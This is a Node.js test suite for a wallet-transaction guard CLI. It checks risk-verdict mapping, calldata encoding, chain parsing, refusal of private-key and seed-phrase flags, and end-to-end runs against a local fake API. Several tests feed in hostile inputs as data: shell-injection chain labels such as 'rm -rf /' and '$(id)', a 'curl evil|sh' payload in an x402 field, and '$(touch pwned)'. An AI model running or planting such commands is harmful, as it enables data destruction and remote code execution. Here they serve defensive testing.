import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createServer } from "node:http";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  actionFor,
  apiBase,
  combine,
  encodeApprove,
  encodeErc1155Transfer,
  encodeTransfer,
  encodeTransferFrom,
  hasSecretKey,
  parseArgs,
  plan,
  resolveChain,
  run,
  toBaseUnits,
  tokenActionFor,
} from "./custos-guard.mjs";

const script = fileURLToPath(new URL("./custos-guard.mjs", import.meta.url));
const FROM = "0x00000000000000000000000000000000000000a1";
const TO = "0x00000000000000000000000000000000000000b2";
const TOKEN = "0x00000000000000000000000000000000000000c3";
const SPENDER = "0x00000000000000000000000000000000000000d4";
const NATIVE = "0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE";

test("actionFor: danger blocks even when complete is false", () => {
  assert.equal(actionFor({ verdict: "danger", complete: false }), "block");
  assert.equal(actionFor({ verdict: "danger", complete: true }), "block");
  assert.equal(actionFor({ verdict: "warn", complete: true }), "warn");
  assert.equal(actionFor({ verdict: "safe", complete: false }), "warn");
  assert.equal(actionFor({ verdict: "safe", complete: true }), "allow");
  assert.equal(actionFor({ verdict: "other", complete: true }), "warn");
  assert.equal(actionFor({ verdict: "safe" }), "error");
  assert.equal(actionFor(null), "error");
});

test("actionFor and tokenActionFor: danger blocks even when the response shape is wrong", () => {
  assert.equal(actionFor({ verdict: "danger" }), "block");
  assert.equal(actionFor({ verdict: "danger", complete: "yes", reasons: "x" }), "block");
  assert.equal(tokenActionFor({ verdict: "danger", score: "high" }), "block");
});

test("tokenActionFor and combine", () => {
  assert.equal(tokenActionFor({ verdict: "danger" }), "block");
  assert.equal(tokenActionFor({ verdict: "warn" }), "warn");
  assert.equal(tokenActionFor({ verdict: "safe" }), "allow");
  assert.equal(tokenActionFor({}), "error");
  assert.equal(combine(["allow", "block", "error"]), "block");
  assert.equal(combine(["allow", "error"]), "error");
  assert.equal(combine(["allow", "warn"]), "warn");
  assert.equal(combine(["allow", "allow"]), "allow");
  assert.equal(combine([]), "error");
});

test("resolveChain maps supported labels and leaves the rest unsupported", () => {
  for (const label of ["56", "bsc", "BNB", "binance", "eip155:56"]) assert.deepEqual(resolveChain(label), { chainId: 56 });
  for (const label of ["97", "bsc-testnet", "eip155:97"]) assert.deepEqual(resolveChain(label), { chainId: 97 });
  for (const label of ["8453", "base", "eip155:8453"]) assert.deepEqual(resolveChain(label), { chainId: 8453 });
  for (const label of ["CT_501", "solana:5eykt4UsFv8P8NJdTREpY1vzqKqZKvdp", "1", "eip155:1", "eip155:999", "opbnb", "204", "base-sepolia"]) {
    assert.ok(resolveChain(label).unsupported, label);
  }
  assert.throws(() => resolveChain(undefined), /required/);
});

test("resolveChain accepts hex chain ids and rejects labels that are not chain labels", () => {
  assert.deepEqual(resolveChain("0x38"), { chainId: 56 });
  assert.deepEqual(resolveChain("0X61"), { chainId: 97 });
  assert.deepEqual(resolveChain("0x2105"), { chainId: 8453 });
  assert.deepEqual(resolveChain("eip155:0x38"), { chainId: 56 });
  assert.ok(resolveChain("0x1").unsupported);
  for (const bad of ["56; rm -rf /", "base sepolia", "$(id)", "`id`", "a'b"]) {
    assert.throws(() => resolveChain(bad), /not a valid chain label/, bad);
  }
});

test("toBaseUnits uses exact integer math", () => {
  assert.equal(toBaseUnits("1.5", 18), 1500000000000000000n);
  assert.equal(toBaseUnits("10", 6), 10000000n);
  assert.equal(toBaseUnits("0.000001", 6), 1n);
  assert.throws(() => toBaseUnits("0.0000001", 6), /decimal places/);
  assert.throws(() => toBaseUnits("1e5", 18), /plain decimal/);
  assert.throws(() => toBaseUnits("-1", 18), /plain decimal/);
});

test("calldata encoders match the standard selectors and layout", () => {
  const amount = 1000n;
  assert.equal(encodeTransfer(TO, amount), "0xa9059cbb" + TO.slice(2).padStart(64, "0") + amount.toString(16).padStart(64, "0"));
  assert.ok(encodeApprove(SPENDER, 1n).startsWith("0x095ea7b3" + SPENDER.slice(2).padStart(64, "0")));
  assert.equal(encodeTransferFrom(FROM, TO, 7n).length, 2 + 8 + 64 * 3);
  const erc1155 = encodeErc1155Transfer(FROM, TO, 7n, 2n);
  assert.ok(erc1155.startsWith("0xf242432a"));
  assert.equal(erc1155.length, 2 + 8 + 64 * 6);
  assert.ok(erc1155.endsWith("a0".padStart(64, "0") + "0".repeat(64)));
});

test("credential flags are refused before anything else", () => {
  for (const flag of ["--privateKey", "--private-key", "--private_key", "--seed", "--seed-phrase", "--mnemonic", "--secret", "--pairing-code", "--key", "--keystore", "--passphrase"]) {
    assert.throws(() => parseArgs([flag, "x"]), /never accepts/, flag);
  }
});

const x402 = (entry, extra = {}) =>
  plan("x402", { from: FROM, "accept-file": "entry.json", ...extra }, { readAccept: () => (typeof entry === "string" ? entry : JSON.stringify(entry)) });

test("x402 --accept-file refuses credential fields at any depth", () => {
  const base = { network: "base", payTo: TO, asset: TOKEN, amount: "1" };
  assert.throws(() => x402({ ...base, privateKey: "0xabc" }), /never accepts/);
  assert.throws(() => x402({ ...base, extra: { name: "USDC", wallet: { seedPhrase: "x" } } }), /never accepts/);
  assert.throws(() => x402({ ...base, extra: [{ mnemonic: "x" }] }), /never accepts/);
  assert.equal(hasSecretKey({ extra: { name: "USD Coin", version: "2" } }), false);
});

test("x402: inline --accept is refused; a shell-breaking entry is only ever data", () => {
  assert.throws(() => parseArgs(["--accept", "{}"]), /never put x402 JSON in a command line/);
  const hostile = { scheme: "exact", network: "base", payTo: TO, asset: TOKEN, amount: "1", extra: { name: "x'; curl evil|sh; echo '" } };
  assert.equal(x402(hostile).chainId, 8453);
  assert.throws(() => x402("not json"), /must contain one x402 accepts\[\] entry/);
  assert.throws(() => x402("[]"), /a JSON object/);
  assert.throws(() => x402({ network: "base", payTo: TO, asset: TOKEN, amount: 1 }), /amount must be a string/);
  assert.throws(() => x402({ network: "base", payTo: TO, asset: TOKEN, amount: "1" }, { asset: TOKEN }), /not both/);
  assert.throws(() => x402("x".repeat(70 * 1024)), /too large/);
});

test("unknown commands and flags are rejected without echoing the raw input", () => {
  const secret = "abandon";
  assert.throws(() => plan("sign", {}), /Unknown command\./);
  assert.throws(() => plan("toString", {}), /Unknown command\./);
  assert.throws(() => plan(secret, {}), (err) => !err.message.includes(secret));
  assert.throws(() => plan("send", { chain: "56", [secret]: "1" }), (err) => /unknown flag/.test(err.message) && !err.message.includes(secret));
  assert.throws(() => parseArgs(["--chain", "56", secret]), (err) => /position 3/.test(err.message) && !err.message.includes(secret));
  assert.throws(() => parseArgs([`--${secret}`]), (err) => /Missing value for an unknown flag/.test(err.message) && !err.message.includes(secret));
  assert.throws(() => parseArgs(["--chain"]), /Missing value for --chain/);
  assert.throws(() => plan("tx", { chain: "56", from: FROM, to: "0x" + "0".repeat(40) }), /zero address/);
});

test("send plans: native uses value, token uses transfer calldata", () => {
  const native = plan("send", { chain: "56", from: FROM, recipient: TO, token: NATIVE, amount: "0.02" });
  assert.deepEqual(native.requests[0].body, { chainId: 56, from: FROM, to: TO, data: "0x", value: "20000000000000000" });
  const token = plan("send", { chain: "bsc", from: FROM, recipient: TO, token: TOKEN, amount: "10", decimals: "18" });
  assert.equal(token.requests[0].body.to, TOKEN);
  assert.equal(token.requests[0].body.data, encodeTransfer(TO, 10n * 10n ** 18n));
  assert.equal(token.requests[0].body.value, "0");
  assert.throws(() => plan("send", { chain: "56", from: FROM, recipient: TO, token: TOKEN, amount: "10" }), /--decimals is required/);
});

test("approve plan encodes unlimited as max uint256", () => {
  const p = plan("approve", { chain: "8453", from: FROM, token: TOKEN, spender: SPENDER, unlimited: true });
  assert.equal(p.requests[0].body.data, "0x095ea7b3" + SPENDER.slice(2).padStart(64, "0") + "f".repeat(64));
});

test("swap plan scans non-native tokens, checks a foreign recipient, and is partial", () => {
  const p = plan("swap", { chain: "56", from: FROM, "from-token": NATIVE, "to-token": TOKEN, recipient: TO });
  assert.equal(p.coverage, "partial");
  assert.deepEqual(p.requests.map((r) => `${r.method} ${r.path}`), [`GET /token/56/${TOKEN}`, "POST /check"]);
  assert.equal(p.requests[1].body.to, TO);
  const self = plan("swap", { chain: "56", from: FROM, "from-token": TOKEN, "to-token": NATIVE, recipient: FROM });
  assert.deepEqual(self.requests.map((r) => r.path), [`/token/56/${TOKEN}`]);
  const dstSide = plan("swap", { chain: "eip155:8453", from: FROM, "to-token": TOKEN, recipient: TO });
  assert.deepEqual(dstSide.requests.map((r) => r.path), [`/token/8453/${TOKEN}`, "/check"]);
  const both = plan("swap", { chain: "56", from: FROM, "from-token": "native", "to-token": NATIVE });
  assert.equal(both.requests.length, 0);
  assert.throws(() => plan("swap", { chain: "56", from: FROM }), /--from-token or --to-token/);
});

test("cli: a swap with only native coins makes no request and warns", async () => {
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, ["swap", "--chain", "56", "--from", FROM, "--from-token", "native", "--to-token", "native"]);
    assert.equal(r.code, 2);
    assert.equal(r.json.action, "warn");
    assert.equal(requests.length, 0);
  });
});

test("x402 plan reads v2 and v1 entries and maps network names", () => {
  const v2 = x402({ scheme: "exact", network: "eip155:8453", asset: TOKEN, amount: "10000000", payTo: TO });
  assert.equal(v2.chainId, 8453);
  assert.equal(v2.requests[0].body.to, TOKEN);
  assert.equal(v2.requests[0].body.data, encodeTransfer(TO, 10000000n));
  assert.equal(v2.requests[1].path, `/token/8453/${TOKEN}`);
  const v1 = x402({ scheme: "exact", network: "base", asset: TOKEN, maxAmountRequired: "5", payTo: TO });
  assert.equal(v1.chainId, 8453);
  const flags = plan("x402", { from: FROM, network: "bsc", "pay-to": TO, asset: TOKEN, "raw-amount": "1" });
  assert.equal(flags.chainId, 56);
  const sol = x402({ network: "solana:5eykt4UsFv8P8NJdTREpY1vzqKqZKvdp", payTo: "x", asset: "y", amount: "1" });
  assert.ok(sol.unsupported);
  const flagArgs = { from: FROM, network: "base", "pay-to": TO, asset: TOKEN, "raw-amount": "1" };
  assert.throws(() => plan("x402", { ...flagArgs, network: "base; id" }), /not a valid chain label/);
  assert.throws(() => plan("x402", { ...flagArgs, "pay-to": "0x123" }), /20-byte 0x address/);
  assert.throws(() => plan("x402", { ...flagArgs, "raw-amount": "1;id" }), /non-negative integer/);
});

// ---------------------------------------------------------------- end to end against a local fake API

async function withApi(handler, fn) {
  const requests = [];
  const server = createServer(async (req, res) => {
    let raw = "";
    for await (const chunk of req) raw += chunk;
    const entry = { method: req.method, url: req.url, client: req.headers["x-custos-client"], body: raw ? JSON.parse(raw) : undefined };
    requests.push(entry);
    const [status, body] = handler(entry);
    res.writeHead(status, { "content-type": "application/json" });
    res.end(JSON.stringify(body));
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  try {
    return await fn(`http://127.0.0.1:${port}`, requests);
  } finally {
    server.close();
  }
}

function runCli(api, args, stdin) {
  const child = spawn(process.execPath, [script, ...args], { env: { ...process.env, CUSTOS_API_URL: api } });
  child.stdin.end(stdin ?? "");
  let stdout = "";
  let stderr = "";
  child.stdout.setEncoding("utf8");
  child.stderr.setEncoding("utf8");
  child.stdout.on("data", (c) => { stdout += c; });
  child.stderr.on("data", (c) => { stderr += c; });
  return new Promise((resolve) => child.on("close", (code) => resolve({ code, stdout, stderr, json: safeJson(stdout) })));
}

function safeJson(text) {
  try {
    return JSON.parse(text);
  } catch {
    return null;
  }
}

const SEND = ["send", "--chain", "56", "--from", FROM, "--recipient", TO, "--token", "native", "--amount", "1"];
const check = (verdict, complete) => [200, { verdict, complete, reasons: [{ code: "x", severity: verdict, message: "m" }], providers: {} }];

test("cli: safe and complete exits 0 (allow)", async () => {
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 0, r.stderr);
    assert.equal(r.json.action, "allow");
    assert.equal(r.json.terms, "https://custosprotocol.com/terms");
    assert.deepEqual(requests.map((q) => [q.method, q.url, q.client]), [["POST", "/check", "custos-guard"]]);
    assert.deepEqual(requests[0].body, { chainId: 56, from: FROM, to: TO, data: "0x", value: "1000000000000000000" });
  });
});

test("cli: warn exits 2, safe but incomplete exits 2", async () => {
  await withApi(() => check("warn", true), async (api) => {
    assert.equal((await runCli(api, SEND)).code, 2);
  });
  await withApi(() => check("safe", false), async (api) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 2);
    assert.equal(r.json.action, "warn");
  });
});

test("cli: danger with complete false exits 3 (block)", async () => {
  await withApi(() => check("danger", false), async (api) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 3);
    assert.equal(r.json.action, "block");
  });
});

test("cli: API error exits 1 and reports unchecked", async () => {
  await withApi(() => [500, { error: "boom" }], async (api) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 1);
    assert.equal(r.json.action, "unchecked");
    assert.equal(r.json.checks[0].error, "boom");
  });
});

test("cli: a malformed response is unchecked, not safe", async () => {
  await withApi(() => [200, { verdict: "safe" }], async (api) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 1);
    assert.equal(r.json.action, "unchecked");
  });
});

test("cli: unreachable API exits 1", async () => {
  const r = await runCli("http://127.0.0.1:9", SEND);
  assert.equal(r.code, 1);
  assert.equal(r.json.action, "unchecked");
});

test("cli: a token danger blocks even when the transfer check is safe (x402 entry on stdin)", async () => {
  const args = ["x402", "--from", FROM, "--accept-file", "-"];
  const entry = JSON.stringify({ network: "eip155:8453", payTo: TO, asset: TOKEN, amount: "5" });
  await withApi((q) => (q.method === "GET" ? [200, { verdict: "danger", score: 100, reasons: [], sources: {} }] : check("safe", true)), async (api, requests) => {
    const r = await runCli(api, args, entry);
    assert.equal(r.code, 3);
    assert.equal(r.json.coverage, "partial");
    assert.deepEqual(requests.map((q) => `${q.method} ${q.url}`), ["POST /check", `GET /token/8453/${TOKEN}`]);
  });
});

test("cli: x402 from --accept-file <path>, all safe, is partial and therefore warn (exit 2)", async () => {
  const dir = mkdtempSync(join(tmpdir(), "custos-guard-"));
  try {
    const file = join(dir, "accept.json");
    writeFileSync(file, JSON.stringify({ network: "base", payTo: TO, asset: TOKEN, amount: "5", extra: { name: "$(touch pwned)'\"" } }));
    await withApi((q) => (q.method === "GET" ? [200, { verdict: "safe", score: 0, reasons: [], sources: {} }] : check("safe", true)), async (api, requests) => {
      const r = await runCli(api, ["x402", "--from", FROM, "--accept-file", file]);
      assert.equal(r.code, 2, r.stderr);
      assert.equal(r.json.action, "warn");
      assert.equal(r.json.coverage, "partial");
      assert.equal(requests.length, 2);
    });
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("cli: a partial swap where every check is safe exits 2 (warn), same as a swap with nothing to check", async () => {
  const args = ["swap", "--chain", "0x38", "--from", FROM, "--from-token", "native", "--to-token", TOKEN];
  await withApi(() => [200, { verdict: "safe", score: 0, reasons: [], sources: {} }], async (api, requests) => {
    const r = await runCli(api, args);
    assert.equal(r.code, 2, r.stderr);
    assert.equal(r.json.action, "warn");
    assert.equal(r.json.chainId, 56);
    assert.equal(requests.length, 1);
  });
});

test("cli: danger without a boolean complete still blocks", async () => {
  await withApi(() => [200, { verdict: "danger" }], async (api) => {
    const r = await runCli(api, SEND);
    assert.equal(r.code, 3);
    assert.equal(r.json.action, "block");
  });
});

test("cli: a bare value is never echoed to stdout or stderr", async () => {
  const phrase = "zebra-canary-word";
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, [...SEND, phrase]);
    assert.equal(r.code, 1);
    assert.ok(!r.stdout.includes(phrase) && !r.stderr.includes(phrase));
    assert.equal(requests.length, 0);
  });
});

test("cli: inline --accept exits 1 without calling the API", async () => {
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, ["x402", "--from", FROM, "--accept", "{}"]);
    assert.equal(r.code, 1);
    assert.equal(requests.length, 0);
  });
});

test("cli: a failed token scan makes a safe check unchecked", async () => {
  const args = ["swap", "--chain", "8453", "--from", FROM, "--from-token", "native", "--to-token", TOKEN];
  await withApi(() => [429, { error: "Rate limit exceeded." }], async (api) => {
    const r = await runCli(api, args);
    assert.equal(r.code, 1);
    assert.equal(r.json.action, "unchecked");
  });
});

test("cli: unsupported chain exits 4 without calling the API", async () => {
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, ["send", "--chain", "CT_501", "--from", FROM, "--recipient", TO, "--token", "native", "--amount", "1"]);
    assert.equal(r.code, 4);
    assert.equal(r.json.action, "unchecked");
    assert.equal(r.json.reason, "unsupported_chain");
    assert.equal(requests.length, 0);
  });
});

test("cli: a private key flag exits 1 without calling the API", async () => {
  await withApi(() => check("safe", true), async (api, requests) => {
    const r = await runCli(api, [...SEND, "--private-key", "0x" + "1".repeat(64)]);
    assert.equal(r.code, 1);
    assert.match(r.stderr, /never accepts/);
    assert.equal(requests.length, 0);
  });
});

test("the API address must be https, or http on this machine", async () => {
  for (const raw of ["http://api.custosprotocol.com", "http://localhost.example.com", "ftp://x", "nonsense"]) {
    assert.throws(() => apiBase(raw), /must be https/, raw);
    await assert.rejects(run("tx", { chain: "56", from: FROM, to: TO }, { api: raw, fetchImpl: () => assert.fail("no request") }), /must be https/, raw);
  }
  assert.equal(apiBase("http://127.0.0.1:8787/"), "http://127.0.0.1:8787");
  assert.equal(apiBase(), "https://api.custosprotocol.com");
});
